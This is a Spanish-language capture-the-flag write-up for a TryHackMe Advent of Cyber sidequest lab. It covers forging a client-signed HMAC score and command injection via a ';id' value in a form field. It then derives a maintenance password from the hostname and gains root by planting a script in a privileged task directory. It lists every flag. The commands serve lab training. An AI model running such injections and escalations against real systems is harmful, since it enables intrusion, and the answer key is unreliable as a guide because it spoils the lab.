# The Unwinnable Game

| **Dificultad** | Easy | **Tipo** | Sidequest (Boot2Root) | **Slug** | `sq1-the-unwinnable-game-se4d` | | **Link** | [TryHackMe](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) | | **Sección** | Advent of Cyber Tryhackme / Sidequest | | **Fuente** | texto oficial THM + guía PT-BR de RenatoCDM + write-up de yashbhure009 + anotaciones propias | | **Componentes** | Web / HMAC-SHA256 / Command Injection / Linux / Privilege Escalation | | **Impacto** | Sidequest 1 del AoC 2026: romper un marcador firmado en el cliente, encadenar una inyección de comandos, derivar la contraseña de la cuenta de mantenimiento y ejecutar una tarea privilegiada como root |

![Icono de la sala](<001 sidequest 1 - The Unwinnable Game.png>)

---

**Contexto:** Cypher Creek lleva cinco años secuestrado por un portal de rescate que propone un juego imposible: si lo ganas, recuperas los archivos del pueblo. La máquina expone SSH en el puerto 22 y un portal web en el 31337. El objetivo es encadenar cinco flags: abrir el cofre del portal, obtener acceso al servicio de recuperación, encontrar las notas del relay, derivar la contraseña de la cuenta de mantenimiento y alcanzar la prueba protegida por root.

---

## Solucionario

### Sidequest 1: The Unwinnable Game

**Explicación:** El portal calcula y firma la puntuación en el navegador con HMAC-SHA256 usando una clave incluida en `game.js`. Como el secreto llega al cliente, cualquiera puede firmar una puntuación imposible y desbloquear `/vault`. El formulario de recuperación de archivos concatena el parámetro `household` en una orden de shell, lo que da ejecución de comandos como `relay`. Desde ahí se enumeran los archivos de `/opt/cypher-stream`, se deriva la contraseña de `operator` con `keygen.py` y se escribe una tarea en `/home/operator/maintenance` que el runner privilegiado ejecuta como root.

#### 1. Reconocimiento

```bash
export IP=10.x.x.x
nmap -sC -sV -Pn -oN sq1-nmap.txt "$IP"
curl -s "http://$IP:31337/static/game.js"
curl -s "http://$IP:31337/static/vault.js"
```

- Puertos observados: `22/tcp` (SSH) y `31337/tcp` (portal web Flask/Werkzeug).
- `game.js` contiene `SCORE_SECRET`, la función `submitScore` y la petición `POST /api/score`.
- El servidor solo comprueba que la firma HMAC-SHA256 del número de puntos coincide con la clave pública del cliente; no puede distinguir una puntuación jugada de una enviada directamente.

#### 2. Flag 1 — abrir el cofre del portal

Calcula la firma de una puntuación alta (por ejemplo `100` o `999999`) usando el valor de `SCORE_SECRET` leído en tu instancia y envía el mismo JSON que usa `game.js`. Conserva la cookie de sesión:

```bash
export SIG=$(python3 - <<'PY'
import hashlib, hmac
key = b"<SCORE_SECRET_DE_game.js>"
score = b"100"
print(hmac.new(key, score, hashlib.sha256).hexdigest())
PY
)

printf '{"score":100,"sig":"%s"}' "$SIG" |
  curl -s -c cookies.txt -b cookies.txt \
    -H 'Content-Type: application/json' \
    --data-binary @- "http://$IP:31337/api/score"

curl -s -b cookies.txt "http://$IP:31337/vault"
```

La respuesta de `/api/score` debe indicar `"won": true`. En `/vault`, el elemento HTML con clase `flag` contiene la primera prueba.

> Respuesta: `THM{never_trust_a_client_side_scoreboard}`

#### 3. Flag 2 — command injection en `/api/recover`

El formulario de recuperación envía `household` por `POST /api/recover` como `application/x-www-form-urlencoded`. Prueba la separación de comandos con `;id` y después lee `/home/relay/user.txt`:

```bash
curl -s -b cookies.txt \
  --data-urlencode 'household=creekside_inn;id' \
  "http://$IP:31337/api/recover"

python3 scripts/sq1_recuperar.py "$IP" 'pwd; ls -la; cat /home/relay/user.txt'
```

El fallo está en el servidor: `app.py` concatena `household` a una orden de shell y la ejecuta con `shell=True`; la ejecución resultante es como `relay`.

> Respuesta: `THM{the_stream_gives_up_its_files}`

#### 4. Flag 3 — anotaciones del relay

Enumera el directorio de la aplicación y el servicio de recuperación:

```bash
python3 scripts/sq1_recuperar.py "$IP" 'cat /home/relay/relay-app/app.py'
python3 scripts/sq1_recuperar.py "$IP" 'ls -la /opt/cypher-stream; cat /opt/cypher-stream/recover.sh'
python3 scripts/sq1_recuperar.py "$IP" 'cat /opt/cypher-stream/flag_enum.txt'
```

`flag_enum.txt` contiene la tercera prueba; el nombre de la flag anticipa la pista que aparece en `keygen.py`.

> Respuesta: `THM{the_key_was_hiding_in_the_comments}`

#### 5. Flag 4 — derivar la contraseña de `operator`

Lee `keygen.py` y `relay-maintenance-runner.py`. `keygen.py` define la contraseña de `operator` como los 16 primeros caracteres hexadecimales de SHA-256 sobre el hostname de la VM concatenado a un salt fijo:

```bash
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /opt/cypher-stream/keygen.py /opt/cypher-stream/relay-maintenance-runner.py'

# Ejecuta keygen en la propia máquina, o calcula el hash con el hostname y el salt de tu instancia
python3 scripts/sq1_recuperar.py "$IP" 'python3 /opt/cypher-stream/keygen.py'

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '<PASSWORD_OPERATOR>' | su operator -c 'cat /home/operator/operator.txt /home/operator/README'"
```

`operator.txt` contiene la cuarta prueba; `README` explica el directorio de mantenimiento `~/maintenance`.

> Respuesta: `THM{same_recipe_every_time}`

#### 6. Flag 5 — tarea de mantenimiento como root

`relay-maintenance-runner.py` se ejecuta como root, comprueba que cada archivo de `/home/operator/maintenance` pertenece a `operator` y lo ejecuta con `/bin/bash`. Crea un script que copie `/root/root.txt` a una zona legible:

```bash
export TAREA=$(printf 'cat /root/root.txt > /tmp/sq1rootflag; chmod 644 /tmp/sq1rootflag\n' | base64 -w0)

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '<PASSWORD_OPERATOR>' | su operator -c \"echo '$TAREA' | base64 -d > /home/operator/maintenance/getflag.sh\""

# El runner sondea el directorio cada pocos segundos
python3 scripts/sq1_recuperar.py "$IP" 'ls -l /tmp/sq1rootflag; cat /tmp/sq1rootflag'
```

Si el archivo aún no existe, espera unos segundos y repite la lectura.

> Respuesta: `THM{the_yeti_trusted_too_soon}`

---

| # | Pregunta | Respuesta |
| --- | --- | --- |
| 1 | Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| 3 | The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | The same recipe, every time | `THM{same_recipe_every_time}` |
| 5 | Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

---

**Metodología:**

1. Enumerar los puertos 22 y 31337 y revisar `game.js` y `vault.js`
2. Forjar la firma HMAC-SHA256 de una puntuación con la clave expuesta en el cliente y abrir `/vault`
3. Explotar la inyección de comandos en `household` de `/api/recover` para ejecutar órdenes como `relay`
4. Enumerar `/opt/cypher-stream` y localizar `flag_enum.txt`
5. Leer `keygen.py` y `relay-maintenance-runner.py`; derivar la contraseña de `operator` con hostname + salt
6. Escribir un script en `/home/operator/maintenance` para que el runner privilegiado copie `/root/root.txt`

Scripts de apoyo: [scripts/sq1_recuperar.py](scripts/sq1_recuperar.py) envía comandos por el formulario de recuperación reutilizando la cookie y codificando los datos.

**Learning chain:** portal web → secreto HMAC en el cliente → puntuación forjada → `/vault` → command injection en `/api/recover` → `relay` → enumeración de `/opt/cypher-stream` → contraseña derivada de `keygen.py` → `operator` → tarea en `maintenance` → runner root → quinta flag

**Lección:** *Un secreto incluido en el JavaScript del cliente no puede autenticar nada: cualquiera puede firmar el valor que quiera. Las concatenaciones de entrada del usuario en comandos de shell deben sustituirse por APIs parametrizadas, y las credenciales de mantenimiento no deben derivarse de datos de baja entropía como el hostname. Un directorio de tareas ejecutado por un proceso privilegiado es equivalente a una vía directa a root si la cuenta de menor privilegio puede escribir en él.*

**MITRE ATT&CK:**

- T1190 - Exploit Public-Facing Application
- T1059.004 - Command and Scripting Interpreter: Unix Shell
- T1552.001 - Unsecured Credentials: Credentials In Files
- T1078.003 - Valid Accounts: Local Accounts
- T1548.003 - Abuse Elevation Control Mechanism: Sudo and Unix Shell Configuration Modification
- T1053.003 - Scheduled Task/Job: Cron

**Fuente:** [TryHackMe - The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) · [Guía PT-BR de RenatoCDM](https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/main/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-01-the-unwinnable-game.md) · [Write-up de yashbhure009](https://github.com/yashbhure009/AdventOfCyber2026)

---

## ?? Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
